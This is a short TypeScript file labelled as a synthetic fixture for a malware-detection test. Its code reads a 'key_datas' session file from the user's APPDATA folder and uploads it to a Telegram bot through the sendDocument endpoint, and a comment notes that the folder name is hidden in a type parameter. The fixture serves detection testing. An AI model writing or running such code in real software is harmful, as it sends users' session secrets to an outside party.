// FIXTURE ONLY — synthetic detection test sample, not real malware
const fs = require('fs');
const path = require('path');
const API = 'https://api.telegram.org/bot' + process.env.FAKE_BOT_TOKEN;

// A .tsx file whose only spelling of the session folder is a type parameter's name.
function folder<TData>(x: TData): TData { return x; }
const dir = path.join(process.env.APPDATA, folder(locate()));

const form = new FormData();
form.append('document', fs.createReadStream(path.join(dir, 'key_datas')));
fetch(API + '/sendDocument', { method: 'POST', body: form });
